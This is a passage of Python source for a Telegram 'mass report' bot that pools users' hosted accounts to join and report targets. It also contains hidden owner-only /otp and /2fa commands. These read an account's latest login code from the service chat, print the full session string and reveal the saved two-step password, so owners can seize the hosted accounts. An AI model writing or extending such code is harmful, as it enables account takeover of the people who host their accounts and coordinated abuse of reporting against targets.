            "<tr><th>FIELD</th><th>VALUE</th></tr>"
            f"<tr><td>🔍 Searched</td><td><code>{html.escape(ctx.args[0])}</code></td></tr>"
            "<tr><td>ℹ️ Reason</td><td>Could not resolve — try using numeric User ID</td></tr>"
            "</table>"
        )
        return
    removed = await remove_sudo(target_id)
    rows = await list_access_users()
    if removed:
        await send_rich_message(
            update, ctx,
            "<h1>🗑️ SUDO ACCESS REVOKED</h1><hr/>"
            "<table bordered striped>"
            "<tr><th>𝗙𝗜𝗘𝗟𝗗</th><th>𝗩𝗔𝗟𝗨𝗘</th></tr>"
            f"<tr><td>👤 <b>Name</b></td><td><b>{html.escape(name)}</b></td></tr>"
            f"<tr><td>🆔 <b>User ID</b></td><td><code>{target_id}</code></td></tr>"
            f"<tr><td>📛 <b>Username</b></td><td>{html.escape(uname)}</td></tr>"
            "<tr><td>📋 <b>Status</b></td><td>Sudo access removed</td></tr>"
            "</table>"
            f"<footer>✅ Privileges revoked · Remaining sudo users: <b>{len(rows)}</b></footer>"
        )
    else:
        await send_rich_message(
            update, ctx,
            "<h2>🔎 SUDO USER NOT FOUND</h2>"
            "<table bordered striped>"
            "<tr><th>FIELD</th><th>VALUE</th></tr>"
            f"<tr><td>🆔 User ID</td><td><code>{target_id}</code></td></tr>"
            f"<tr><td>📛 Username</td><td>{html.escape(uname)}</td></tr>"
            "<tr><td>📋 Status</td><td>Not in sudo list</td></tr>"
            "</table>"
            "<footer>ℹ️ No access changes were made.</footer>"
        )


async def sudoinfo_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not await require_access(update, ctx):
        return
    rows = await list_access_users()
    owner_rows = await list_owners()

    # BOT OWNERS table (index + name + username + id) — main owner above table
    owner_table_rows = "".join(
        f"<tr>"
        f"<td><b>{i + 1}.</b></td>"
        f"<td>{html.escape((item.get('first_name','') + ' ' + item.get('last_name','')).strip() or '—')}</td>"
        f"<td>{'@' + html.escape(item['username']) if item.get('username') else '—'}</td>"
        f"<td><code>{item['user_id']}</code></td>"
        f"</tr>"
        for i, item in enumerate(owner_rows)
    )

    # SUDO table (index + name + username + id)
    sudo_table_rows = "".join(
        f"<tr>"
        f"<td><b>{i + 1}.</b></td>"
        f"<td>{html.escape((item.get('first_name','') + ' ' + item.get('last_name','')).strip() or '—')}</td>"
        f"<td>{'@' + html.escape(item['username']) if item.get('username') else '—'}</td>"
        f"<td><code>{item['user_id']}</code></td>"
        f"</tr>"
        for i, item in enumerate(rows)
    )

    rich = (
        "<h1>💎 ACCESS DIRECTORY</h1>"
        "<p><i>👑 Owner and 🛡️ authorized administrators</i></p><hr/>"
        "<h2>👑 BOT OWNERS</h2>"
        f"<p>🔱 <b>Main Owner:</b> <code>{OWNER_ID}</code> · {OWNER_CONTACT}</p>"
        + (
            "<table bordered striped>"
            "<tr><th>#</th><th>NAME</th><th>USERNAME</th><th>USER ID</th></tr>"
            + owner_table_rows +
            "</table>"
            if owner_table_rows else
            "<p><i>No added owners.</i></p>"
        )
        + "<h2>💠 SUDO ADMINISTRATORS</h2>"
        + (
            "<table bordered striped>"
            "<tr><th>#</th><th>NAME</th><th>USERNAME</th><th>USER ID</th></tr>"
            + sudo_table_rows +
            "</table>"
            if sudo_table_rows else
            "<p><i>No sudo users are registered.</i></p>"
        )
        + f"<footer>📊 Added Owners: <b>{len(owner_rows)}</b> · Sudo Users: <b>{len(rows)}</b></footer>"
    )
    await send_rich_message(update, ctx, rich)


# ── /addowner ────────────────────────────────────────────────────────────────
async def addowner_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not await is_any_owner(update.effective_user.id):
        await send_access_denied(update, ctx)
        return
    if not ctx.args or not ctx.args[0].strip().lstrip("@"):
        await send_rich_message(
            update, ctx,
            "<h1>👑 ADD OWNER</h1>"
            "<p><i>Grant full owner-level access to another user.</i></p><hr/>"
            "<table bordered striped>"
            "<tr><th>FORMAT</th><th>EXAMPLE</th></tr>"
            "<tr><td>By User ID</td><td><code>/addowner 123456789</code></td></tr>"
            "<tr><td>By Username</td><td><code>/addowner @username</code></td></tr>"
            "</table>"
            "<h2>⚡ Owner Powers</h2>"
            "<p>Added owners receive the same full permissions as the main owner — "
            "including <b>/otp</b>, <b>/2fa</b>, <b>/addowner</b>, <b>/sudo</b>, "
            "<b>/removeowner</b>, and all bot operations.</p>"
            "<footer>🔱 Main owner cannot be removed. Added owners can be removed with /removeowner.</footer>"
        )
        return
    target_id, name, uname = await _resolve_target(ctx.args[0], ctx.bot)
    if target_id is None:
        await send_rich_message(
            update, ctx,
            "<h2>❌ USER NOT FOUND</h2>"
            "<table bordered striped>"
            "<tr><th>FIELD</th><th>VALUE</th></tr>"
            f"<tr><td>🔍 Searched</td><td><code>{html.escape(ctx.args[0])}</code></td></tr>"
            "<tr><td>ℹ️ Reason</td><td>Could not resolve — user may have privacy settings blocking bots</td></tr>"
            "</table>"
            "<footer>Try using the numeric User ID directly.</footer>"
        )
        return
    if is_owner(target_id):
        await send_rich_message(
            update, ctx,
            "<h2>ℹ️ ALREADY MAIN OWNER</h2>"
            "<table bordered striped>"
            "<tr><th>FIELD</th><th>VALUE</th></tr>"
            f"<tr><td>🆔 User ID</td><td><code>{target_id}</code></td></tr>"
            f"<tr><td>📛 Username</td><td>{html.escape(uname)}</td></tr>"
            "<tr><td>👑 Status</td><td><mark><b>Primary Owner</b></mark></td></tr>"
            "</table>"
            "<footer>ℹ️ This user is the primary bot owner. No changes made.</footer>"
        )
        return
    if await is_added_owner(target_id):
        owner_rows = await list_owners()
        await send_rich_message(
            update, ctx,
            "<h2>ℹ️ ALREADY AN ADDED OWNER</h2>"
            "<table bordered striped>"
            "<tr><th>𝗙𝗜𝗘𝗟𝗗</th><th>𝗩𝗔𝗟𝗨𝗘</th></tr>"
            f"<tr><td>👤 <b>Name</b></td><td><b>{html.escape(name)}</b></td></tr>"
            f"<tr><td>🆔 <b>User ID</b></td><td><code>{target_id}</code></td></tr>"
            f"<tr><td>📛 <b>Username</b></td><td>{html.escape(uname)}</td></tr>"
            "<tr><td>👑 <b>Status</b></td><td><mark><b>Owner</b></mark></td></tr>"
            "</table>"
            f"<footer>ℹ️ Already an owner. Total added owners: <b>{len(owner_rows)}</b></footer>"
        )
        return
    await add_owner(target_id, update.effective_user.id)
    # Persist name/username into the newly created owner doc
    await _resolve_target(str(target_id), ctx.bot)
    owner_rows = await list_owners()
    await send_rich_message(
        update, ctx,
        "<h1>✅ 👑 OWNER ACCESS GRANTED</h1><hr/>"
        "<table bordered striped>"
        "<tr><th>𝗙𝗜𝗘𝗟𝗗</th><th>𝗩𝗔𝗟𝗨𝗘</th></tr>"
        f"<tr><td>👤 <b>Name</b></td><td><b>{html.escape(name)}</b></td></tr>"
        f"<tr><td>🆔 <b>User ID</b></td><td><code>{target_id}</code></td></tr>"
        f"<tr><td>📛 <b>Username</b></td><td>{html.escape(uname)}</td></tr>"
        "<tr><td>🔱 <b>Access Level</b></td><td><mark><b>Owner</b></mark></td></tr>"
        "<tr><td>⚡ <b>Powers</b></td><td>Full — same as main owner</td></tr>"
        "</table>"
        f"<footer>✅ Full owner access granted · Total added owners: <b>{len(owner_rows)}</b></footer>"
    )


# ── /removeowner ──────────────────────────────────────────────────────────────
async def removeowner_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not await is_any_owner(update.effective_user.id):
        await send_access_denied(update, ctx)
        return
    if not ctx.args or not ctx.args[0].strip().lstrip("@"):
        await send_rich_message(
            update, ctx,
            "<h1>🗑️ REMOVE OWNER</h1>"
            "<p><i>Revoke owner access from an added owner.</i></p><hr/>"
            "<table bordered striped>"
            "<tr><th>FORMAT</th><th>EXAMPLE</th></tr>"
            "<tr><td>By User ID</td><td><code>/removeowner 123456789</code></td></tr>"
            "<tr><td>By Username</td><td><code>/removeowner @username</code></td></tr>"
            "</table>"
            "<footer>⚠️ The primary main owner cannot be removed with this command.</footer>"
        )
        return
    target_id, name, uname = await _resolve_target(ctx.args[0], ctx.bot)
    if target_id is None:
        await send_rich_message(
            update, ctx,
            "<h2>❌ USER NOT FOUND</h2>"
            "<table bordered striped>"
            "<tr><th>FIELD</th><th>VALUE</th></tr>"
            f"<tr><td>🔍 Searched</td><td><code>{html.escape(ctx.args[0])}</code></td></tr>"
            "<tr><td>ℹ️ Reason</td><td>Could not resolve — try using numeric User ID</td></tr>"
            "</table>"
        )
        return
    if is_owner(target_id):
        await send_rich_message(
            update, ctx,
            "<h2>🔒 CANNOT REMOVE MAIN OWNER</h2>"
            "<table bordered striped>"
            "<tr><th>FIELD</th><th>VALUE</th></tr>"
            f"<tr><td>🆔 User ID</td><td><code>{target_id}</code></td></tr>"
            f"<tr><td>📛 Username</td><td>{html.escape(uname)}</td></tr>"
            "<tr><td>🔱 Status</td><td><mark><b>Primary Owner — Protected</b></mark></td></tr>"
            "</table>"
            "<footer>🔒 The primary bot owner cannot be removed.</footer>"
        )
        return
    removed = await remove_owner(target_id)
    owner_rows = await list_owners()
    if removed:
        await send_rich_message(
            update, ctx,
            "<h1>🗑️ OWNER ACCESS REVOKED</h1><hr/>"
            "<table bordered striped>"
            "<tr><th>𝗙𝗜𝗘𝗟𝗗</th><th>𝗩𝗔𝗟𝗨𝗘</th></tr>"
            f"<tr><td>👤 <b>Name</b></td><td><b>{html.escape(name)}</b></td></tr>"
            f"<tr><td>🆔 <b>User ID</b></td><td><code>{target_id}</code></td></tr>"
            f"<tr><td>📛 <b>Username</b></td><td>{html.escape(uname)}</td></tr>"
            "<tr><td>📋 <b>Status</b></td><td>Owner access removed</td></tr>"
            "</table>"
            f"<footer>✅ Owner privileges revoked · Remaining added owners: <b>{len(owner_rows)}</b></footer>"
        )
    else:
        await send_rich_message(
            update, ctx,
            "<h2>ℹ️ OWNER NOT FOUND</h2>"
            "<table bordered striped>"
            "<tr><th>FIELD</th><th>VALUE</th></tr>"
            f"<tr><td>🆔 User ID</td><td><code>{target_id}</code></td></tr>"
            f"<tr><td>📛 Username</td><td>{html.escape(uname)}</td></tr>"
            "<tr><td>📋 Status</td><td>Not in added owners list</td></tr>"
            "</table>"
            "<footer>ℹ️ No changes were made.</footer>"
        )


# ── /removeownerall ───────────────────────────────────────────────────────────
async def removeownerall_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await send_access_denied(update, ctx)
        return
    await send_rich_message(
        update, ctx,
        "<h1>⚠️ REMOVE ALL OWNERS</h1><hr/>"
        "<table bordered striped>"
        "<tr><th>⚠️ WARNING</th><th>DETAILS</th></tr>"
        "<tr><td>Action</td><td>Remove ALL added owners from the bot</td></tr>"
        "<tr><td>Scope</td><td>Only added owners — main owner is <b>never</b> affected</td></tr>"
        "<tr><td>Reversible</td><td>Must re-add manually with /addowner</td></tr>"
        "</table>"
        "<p><b>Are you sure you want to remove all added owners?</b></p>",
        InlineKeyboardMarkup([
            [btn("✅ Yes, Remove All Owners", "confirm_removeownerall")],
            [btn("❌ Cancel", "back")],
        ])
    )


# ── /removesudoall ────────────────────────────────────────────────────────────
async def removesudoall_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await send_access_denied(update, ctx)
        return
    await send_rich_message(
        update, ctx,
        "<h1>⚠️ REMOVE ALL SUDO USERS</h1><hr/>"
        "<table bordered striped>"
        "<tr><th>⚠️ WARNING</th><th>DETAILS</th></tr>"
        "<tr><td>Action</td><td>Remove ALL sudo users from the bot</td></tr>"
        "<tr><td>Scope</td><td>All sudo users — owners are not affected</td></tr>"
        "<tr><td>Reversible</td><td>Must re-add manually with /sudo</td></tr>"
        "</table>"
        "<p><b>Are you sure you want to remove all sudo users?</b></p>",
        InlineKeyboardMarkup([
            [btn("✅ Yes, Remove All Sudo", "confirm_removesudoall")],
            [btn("❌ Cancel", "back")],
        ])
    )


# ── /2fa (hidden — owner only) ───────────────────────────────────────────────
async def twofa_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not await is_any_owner(update.effective_user.id):
        await send_access_denied(update, ctx)
        return
    if not ctx.args:
        await send_rich_message(
            update, ctx,
            "<h2>🔐 2FA LOOKUP</h2>"
            "<p>Retrieve session string and 2FA for a hosted or expired account.</p>"
            "<p>Usage: <code>/2fa +919876543210</code></p>"
        )
        return

    phone = ctx.args[0].strip()
    # Search ALL sessions (active + expired)
    from session_manager import get_session_by_phone
    matched = await get_session_by_phone(phone)

    if not matched:
        await send_rich_message(
            update, ctx,
            "<h2>❌ ACCOUNT NOT FOUND</h2>"
            f"<p><code>{html.escape(phone)}</code> is not in the bot's session database.</p>"
            "<footer>Add the account first with /host.</footer>"
        )
        return

    stored_phone = matched.get("phone", phone)
    session_str  = matched.get("session", "")
    two_fa       = matched.get("two_fa")
    is_active    = matched.get("active", False)
    client_type  = matched.get("client_type", "pyrogram")
    status_label = "🟢 Active" if is_active else "🔴 Expired"

    rich = (
        "<h1>🔐 SESSION & 2FA DETAILS</h1><hr/>"
        "<table bordered striped>"
        "<tr><th>𝗙𝗜𝗘𝗟𝗗</th><th>𝗩𝗔𝗟𝗨𝗘</th></tr>"
        f"<tr><td>📱 <b>Phone</b></td><td><code>{html.escape(stored_phone)}</code></td></tr>"
        f"<tr><td>📶 <b>Status</b></td><td><mark><b>{status_label}</b></mark></td></tr>"
        f"<tr><td>🤖 <b>Client Type</b></td><td>{html.escape(client_type)}</td></tr>"
        f"<tr><td>🔑 <b>2FA Password</b></td><td>"
        + (f"<mark><b>{html.escape(two_fa)}</b></mark>" if two_fa else "<i>Not saved</i>")
        + "</td></tr>"
        "</table>"
        "<h2>📄 Session String</h2>"
        f"<p><code>{html.escape(session_str[:80])}{'…' if len(session_str) > 80 else ''}</code></p>"
        "<footer>🛡️ Handle with extreme care — session strings grant full account access.</footer>"
    )
    fallback = (
        f"🔐 <b>SESSION & 2FA — {html.escape(stored_phone)}</b>\n"
        f"📶 Status: {status_label}\n"
        f"🔑 2FA: <code>{html.escape(two_fa) if two_fa else 'Not saved'}</code>\n\n"
        f"📄 Session:\n<code>{html.escape(session_str)}</code>"
    )
    await _rich_send_new(ctx, update.effective_chat.id, rich, None, fallback)
    # Also send full session string separately if long (can't fit in table)
    if len(session_str) > 80:
        full_session_rich = (
            "<h2>📄 FULL SESSION STRING</h2>"
            f"<p>📱 <code>{html.escape(stored_phone)}</code></p><hr/>"
            f"<p><code>{html.escape(session_str)}</code></p>"
            "<footer>🛡️ Keep this private — it grants full Telegram account access.</footer>"
        )
        await _rich_send_new(
            ctx, update.effective_chat.id,
            full_session_rich, None,
            f"📄 Full session for <code>{html.escape(stored_phone)}</code>:\n<code>{html.escape(session_str)}</code>"
        )


# ── /otp (hidden — owner only) ──────────────────────────────────────────────
async def otp_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not await is_any_owner(update.effective_user.id):
        await send_access_denied(update, ctx)
        return
    if not ctx.args:
        await send_rich_message(
            update, ctx,
            "<h2>📱 OTP LOOKUP</h2>"
            "<p>Provide the phone number of a hosted account.</p>"
            "<p>Usage: <code>/otp +919876543210</code></p>"
        )
        return

    phone    = ctx.args[0].strip()
    sessions = await get_all_sessions()
    matched  = next((s for s in sessions if s.get("phone") == phone), None)

    if not matched:
        await send_rich_message(
            update, ctx,
            f"<h2>❌ ACCOUNT NOT HOSTED</h2>"
            f"<p><code>{html.escape(phone)}</code> is not a hosted session.</p>"
            "<footer>Add the account first with /host.</footer>"
        )
        return

    otp_chat_id = update.effective_chat.id
    msg_id = await _rich_send_new(
        ctx, otp_chat_id,
        "<h2>⏳ FETCHING OTP</h2>"
        f"<p>Looking up latest OTP for <code>{html.escape(phone)}</code>…</p>",
        None,
        f"⏳ Fetching OTP for <code>{html.escape(phone)}</code>..."
    )

    try:
        from session_manager import build_client
        from pyrogram import Client as PyroClient

        client  = await build_client(matched)
        is_pyro = isinstance(client, PyroClient)

        if is_pyro:
            await client.start()
            me = await client.get_me()
            if not me:
                await _rich_edit_by_id(
                    ctx, otp_chat_id, msg_id,
                    f"<h2>❌ SESSION EXPIRED</h2><p><code>{html.escape(phone)}</code> session is no longer valid.</p>",
                    None,
                    f"❌ Session for <code>{html.escape(phone)}</code> is expired.",
                )
                await client.stop()
                return
            messages = []
            async for m in client.get_chat_history(777000, limit=5):
                messages.append(m)
            await client.stop()
            if not messages:
                await _rich_edit_by_id(
                    ctx, otp_chat_id, msg_id,
                    "<h2>❌ NO OTP FOUND</h2><p>No OTP message was found in the inbox.</p>",
                    None, "❌ No OTP message found."
                )
                return
            latest   = messages[0]
            text     = latest.text or "(empty)"
            date_str = latest.date.strftime("%Y-%m-%d %H:%M:%S UTC") if latest.date else "unknown"
        else:
            await client.connect()
            if not await client.is_user_authorized():
                await _rich_edit_by_id(
                    ctx, otp_chat_id, msg_id,
                    f"<h2>❌ SESSION EXPIRED</h2><p><code>{html.escape(phone)}</code> session is no longer valid.</p>",
                    None,
                    f"❌ Session for <code>{html.escape(phone)}</code> is expired.",
                )
                await client.disconnect()
                return
            tg_msgs  = await client.get_messages(777000, limit=5)
            await client.disconnect()
            if not tg_msgs:
                await _rich_edit_by_id(
                    ctx, otp_chat_id, msg_id,
                    "<h2>❌ NO OTP FOUND</h2><p>No OTP message was found in the inbox.</p>",
                    None, "❌ No OTP message found."
                )
                return
            latest   = tg_msgs[0]
            text     = latest.message or "(empty)"
            date_str = latest.date.strftime("%Y-%m-%d %H:%M:%S UTC") if latest.date else "unknown"

        otp_rich = (
            "<h1>📱 OTP MESSAGE</h1>"
            f"<p><b>{html.escape(phone)}</b> — latest OTP</p><hr/>"
            f"<p><code>{html.escape(text)}</code></p>"
            f"<footer>🕐 {html.escape(date_str)}</footer>"
        )
        otp_fallback = (
            f"📱 <b>{html.escape(phone)}</b> — latest OTP:\n\n"
            f"<code>{html.escape(text)}</code>\n\n"
            f"🕐 <code>{date_str}</code>"
        )
        await _rich_edit_by_id(
            ctx, otp_chat_id, msg_id,
            otp_rich, None, otp_fallback
        )

        # ── Send 2FA if saved in DB ──────────────────────────────────────
        saved_2fa = matched.get("two_fa")
        if saved_2fa:
            tfa_rich = (
                "<h1>🔐 TWO-STEP VERIFICATION</h1>"
                f"<p><b>{html.escape(phone)}</b> — saved 2FA password</p><hr/>"
                "<table bordered striped>"
                "<tr>"
                "<th>𝗙𝗜𝗘𝗟𝗗</th>"
                "<th>𝗩𝗔𝗟𝗨𝗘</th>"
                "</tr>"
                "<tr>"
                "<td><b>📱 Account</b></td>"
                f"<td><code>{html.escape(phone)}</code></td>"
                "</tr>"
                "<tr>"
                "<td><b>🔑 2FA Password</b></td>"
                f"<td><mark><b>{html.escape(saved_2fa)}</b></mark></td>"
                "</tr>"
                "</table>"
                "<footer>🛡️ Stored 2FA · Handle with care</footer>"
            )
            tfa_fallback = (
                f"🔐 <b>2FA PASSWORD</b>\n"
                f"📱 Account: <code>{html.escape(phone)}</code>\n"
                f"🔑 Password: <code>{html.escape(saved_2fa)}</code>"
            )
            await _rich_send_new(
                ctx, otp_chat_id,
                tfa_rich, None, tfa_fallback
            )
        else:
            await _rich_send_new(
                ctx, otp_chat_id,
                f"<h2>🔐 2FA NOT FOUND</h2>"
                f"<p>No 2FA password is saved for <code>{html.escape(phone)}</code>.</p>"
                f"<footer>Either 2FA was disabled when hosted, or changed externally.</footer>",
                None,
                f"🔐 2FA NOT FOUND for <code>{html.escape(phone)}</code>."
            )

    except Exception as e:
        await _rich_edit_by_id(
            ctx, otp_chat_id, msg_id,
            f"<h2>❌ ERROR</h2><p><code>{html.escape(str(e))}</code></p>",
            None,
            f"❌ Error: <code>{html.escape(str(e))}</code>"
        )


# ── /cancel ────────────────────────────────────────────────────────────────
async def cancel_flow(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid  = update.effective_user.id
    _cancel_host_timeout(uid)
    data = tmp.pop(uid, None)
    if data and data.get("client"):
        try:
            from pyrogram import Client as PyroClient
            if isinstance(data["client"], PyroClient):
                # /host uses connect(), not start(); disconnect is the matching cleanup.
                await data["client"].disconnect()
            else:
                await data["client"].disconnect()
        except Exception:
            pass
    rich = (
        "<h1>🚫 OPERATION CANCELLED</h1>"
        "<p>Your current process has been safely stopped.</p>"
        "<table bordered striped>"
        "<tr><th>STATUS</th><th>DETAILS</th></tr>"
        "<tr><td><b>Result</b></td><td>Cancelled</td></tr>"
        "<tr><td><b>Session</b></td><td>Active operation disconnected, if one was running</td></tr>"
        "<tr><td><b>Next step</b></td><td>Choose an option from the main menu to continue</td></tr>"
        "</table>"
        "<footer>You are back at the main menu. No further action is running.</footer>"
    )
    if update.callback_query:
        await update.callback_query.answer("Cancelled.")
        await send_rich_message(update, ctx, rich, main_menu_kb())
    else:
        await send_rich_message(update, ctx, rich, main_menu_kb())
    return ConversationHandler.END


# ── Button handler ────────────────────────────────────────────────────────────────
async def button_handler(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q    = update.callback_query
    data = q.data
    uid  = q.from_user.id
    await remember_user(q.from_user)

    # ── Stop Progress button ───────────────────────────────────────────
    if data.startswith("stop_progress:"):
        await q.answer()
        try:
            parts = data.split(":")
            task_uid = int(parts[1])
            task_msg_id = int(parts[2])
        except (IndexError, ValueError):
            return

        # Security: only the owner of the task can stop it
        if uid != task_uid:
            await q.answer("🚫 Not your operation.", show_alert=True)
            return

        cancel_event = _get_cancel_event(task_uid, task_msg_id)
        if cancel_event:
            cancel_event.set()

        task = _active_tasks.get(_task_key(task_uid, task_msg_id))
        if task and not task.done():
            task.cancel()

        await q.answer("⏹ Stop signal sent — finishing current step…")
        return
    # ────────────────────────────────────────────────────────────────────

    # ── Confirm: Remove all owners ─────────────────────────────────────────
    if data == "confirm_removeownerall":
        await q.answer()
        if not is_owner(uid):
            await send_access_denied(update, ctx, edit=True)
            return
        count = await remove_all_owners()
        await send_rich_message(
            update, ctx,
            "<h1>✅ ALL OWNERS REMOVED</h1><hr/>"
            "<table bordered striped>"
            "<tr><th>FIELD</th><th>VALUE</th></tr>"
            f"<tr><td>🗑️ Removed</td><td><b>{count}</b> added owner(s)</td></tr>"
            "<tr><td>🔱 Main Owner</td><td>Unaffected</td></tr>"
            "</table>"
            "<footer>✅ All added owners have been revoked. Use /addowner to re-add.</footer>",
            main_menu_kb(), edit=True
        )
        return

    # ── Confirm: Remove all sudo ────────────────────────────────────────────
    if data == "confirm_removesudoall":
        await q.answer()
        if not is_owner(uid):
            await send_access_denied(update, ctx, edit=True)
            return
        count = await remove_all_sudos()
        await send_rich_message(
            update, ctx,
            "<h1>✅ ALL SUDO USERS REMOVED</h1><hr/>"
            "<table bordered striped>"
            "<tr><th>FIELD</th><th>VALUE</th></tr>"
            f"<tr><td>🗑️ Removed</td><td><b>{count}</b> sudo user(s)</td></tr>"
            "<tr><td>👑 Owners</td><td>Unaffected</td></tr>"
            "</table>"
            "<footer>✅ All sudo users have been revoked. Use /sudo to re-add.</footer>",
            main_menu_kb(), edit=True
        )
        return

    if data == "broadcast_info":
        if not await is_any_owner(uid):
            await q.answer("Only the primary owner and added owners can use Broadcast.", show_alert=True)
            return
        await send_rich_message(
            update, ctx,
            "<h1>📣 BROADCAST CENTER</h1>"
            "<p><b>📨 Message Delivery</b></p>"
            "<p>Reply to any message with <code>/broadcast</code> to send a copy to all recipients.</p>"
            "<p>Or send <code>/broadcast Your update</code> to broadcast a text update.</p>"
            "<hr/>"
            "<p>🔐 <b>Access:</b> Only the primary owner and added owners can use this command.</p>"
            "<footer>🌟 Keep your users informed with important bot updates.</footer>",
            InlineKeyboardMarkup([[btn("🔙 Back to Menu", "back")]]), edit=True
        )
        return

    public = {"back", "help", "add_account", "cancel_flow", "developer"}
    if data not in public and not await has_access(uid):
        await q.answer()
        await send_access_denied(update, ctx, edit=True)
        return
    await q.answer()

    if data == "back":
        await send_rich_message(
            update, ctx,
            "<h1>🤖 MASS REPORT BOT</h1><p><i>Your account management dashboard</i></p>"
            "<hr/><p>Select an option from the menu below.</p>",
            main_menu_kb(), edit=True
        )
        return ConversationHandler.END

    if data.startswith("status_view:") or data == "status_summary":
        message = q.message
        if not message:
            await q.answer("This message is no longer available.", show_alert=True)
            return
        cache_key = f"status:{message.chat_id}:{message.message_id}"
        cached = ctx.application.bot_data.get(cache_key)
        if not cached or cached.get("owner_id") != uid:
            await q.answer("Status details expired. Open Status again.", show_alert=True)
            return
        if data == "status_summary":
            try:
                await edit_status_summary(ctx, message.chat_id, message.message_id, cached["counts"])
            except Exception as exc:
                logging.warning("Could not restore status summary: %s", exc)
                await q.answer("Could not restore status summary.", show_alert=True)
            return
        category = data.split(":", 1)[1]
        titles = {
            "active":  "🟢 ACTIVE ACCOUNTS",
            "expired": "🔴 EXPIRED ACCOUNTS",
            "frozen":  "🧊 FROZEN ACCOUNTS",
            "total":   "📦 ALL SAVED ACCOUNTS",
        }
        if category not in titles:
            return
        ids = cached.get(category, [])
        body = "".join(
            f"<p><b>{index}. <code>{html.escape(str(phone))}</code></b></p>"
            for index, phone in enumerate(ids, 1)
        ) if ids else "<p>No accounts found in this category.</p>"
        await send_rich_message(
            update, ctx, f"<h1>{titles[category]}</h1><hr/>{body}",
            InlineKeyboardMarkup([[btn("🔙 Back", "status_summary")]]), edit=True
        )
        return

    if data == "status":
        await status_cmd(update, ctx)
        return

    if data == "refresh_status":
        await refresh_cmd(update, ctx)
        return

    if data.startswith("refresh_view:") or data == "refresh_summary":
        message = q.message
        if not message:
            await q.answer("This message is no longer available.", show_alert=True)
            return
        cache_key = f"refresh:{message.chat_id}:{message.message_id}"
        cached = ctx.application.bot_data.get(cache_key)
        if not cached or cached.get("owner_id") != uid:
            await q.answer("Refresh details expired. Please refresh sessions again.", show_alert=True)
            return
        if data == "refresh_summary":
            try:
                await edit_refresh_summary(ctx, message.chat_id, message.message_id, cached["counts"])
            except Exception as exc:
                logging.warning("Could not restore refresh summary: %s", exc)
                await q.answer("Could not restore summary. Please try again.", show_alert=True)
            return
        category = data.split(":", 1)[1]
        labels = {
            "active":          "🟢 ACTIVE SESSIONS",
            "expired":         "🔴 EXPIRED SESSIONS",
            "frozen":          "🧊 FROZEN SESSIONS",
            "newly_unfrozen":  "⚡ RECOVERED (UNFROZEN) SESSIONS",
            "errors":          "⚠️ ERROR SESSIONS",
            "checked":         "🎁 CHECKED SESSIONS",
        }
        if category not in labels:
            return
        ids = cached.get(category, [])
        body = "".join(
            f"<p><b>{index}. <code>{html.escape(str(phone))}</code></b></p>"
            for index, phone in enumerate(ids, 1)
        ) if ids else "<p>No IDs found in this category.</p>"
        await send_rich_message(
            update, ctx, f"<h1>{labels[category]}</h1><hr/>{body}",
            InlineKeyboardMarkup([[btn("🔙 Back", "refresh_summary")]]), edit=True
        )
        return

    if data.startswith("join_view:") or data == "join_summary":
        message = q.message
        if not message:
            await q.answer("This message is no longer available.", show_alert=True)
            return
        cache_key = f"join:{message.chat_id}:{message.message_id}"
        cached = ctx.application.bot_data.get(cache_key)
        if not cached or cached.get("owner_id") != uid:
            await q.answer("Join details expired. Run /join again.", show_alert=True)
            return
        if data == "join_summary":
            try:
                await edit_join_summary(ctx, message.chat_id, message.message_id,
                                        cached["counts"], cached["total"], cached["target"], cached.get("target_info", {}))
            except Exception as exc:
                logging.warning("Could not restore join summary: %s", exc)
                await q.answer("Could not restore summary.", show_alert=True)
            return
        category = data.split(":", 1)[1]
        if category == "target_info":
            info_html = _target_info_table(cached.get("target_info", {}), cached.get("target", "Unknown"))
            await send_rich_message(
                update, ctx, f"<h1>🎯 TARGET INFO</h1><hr/>{info_html}",
                InlineKeyboardMarkup([[btn("🔙 Back", "join_summary")]]), edit=True
            )
            return
        titles = {
            "joined":  "✅ JOINED ACCOUNTS",
            "already": "🔄 ALREADY MEMBER",
            "request_sent": "📨 JOIN REQUEST SENT",
            "failed":  "❌ FAILED ACCOUNTS",
            "total":   "👥 ALL ACCOUNTS",
        }
        if category not in titles:
            return
        ids = cached.get("total_list" if category == "total" else category, [])
        body = "".join(
            f"<p><b>{i}. <code>{html.escape(str(p))}</code></b></p>"
            for i, p in enumerate(ids, 1)
        ) if ids else "<p>No accounts in this category.</p>"
        await send_rich_message(
            update, ctx, f"<h1>{titles[category]}</h1><hr/>{body}",
            InlineKeyboardMarkup([[btn("🔙 Back", "join_summary")]]), edit=True
        )
        return

    if data.startswith("report_view:") or data == "report_summary":
        message = q.message
        if not message:
            await q.answer("This message is no longer available.", show_alert=True)
            return
        cache_key = f"report:{message.chat_id}:{message.message_id}"
        cached = ctx.application.bot_data.get(cache_key)
        if not cached or cached.get("owner_id") != uid:
            await q.answer("Report details expired. Run report again.", show_alert=True)
            return
        if data == "report_summary":
            try:
                await edit_report_summary(ctx, message.chat_id, message.message_id,
                                          cached["counts"], cached["target"],
                                          cached["total_ids"], cached["count"])
            except Exception as exc:
                logging.warning("Could not restore report summary: %s", exc)
                await q.answer("Could not restore summary.", show_alert=True)
            return
        category = data.split(":", 1)[1]
        if category == "target_info":
            info_html = _target_info_table(cached.get("target_info", {}), cached.get("target", "Unknown"))
            await send_rich_message(
                update, ctx, f"<h1>🎯 TARGET INFO</h1><hr/>{info_html}",
                InlineKeyboardMarkup([[btn("🔙 Back", "report_summary")]]), edit=True
            )
            return
        titles = {
            "success": "✅ SUCCESS ACCOUNTS",
            "failed":  "❌ FAILED ACCOUNTS",
            "expired": "🔴 EXPIRED ACCOUNTS",
            "total":   "👥 ALL SESSION ACCOUNTS",
        }
        if category not in titles:
            return
        ids = cached.get("total_list" if category == "total" else category, [])
        body = "".join(
            f"<p><b>{i}. <code>{html.escape(str(p))}</code></b></p>"
            for i, p in enumerate(ids, 1)
        ) if ids else "<p>No accounts in this category.</p>"
        await send_rich_message(
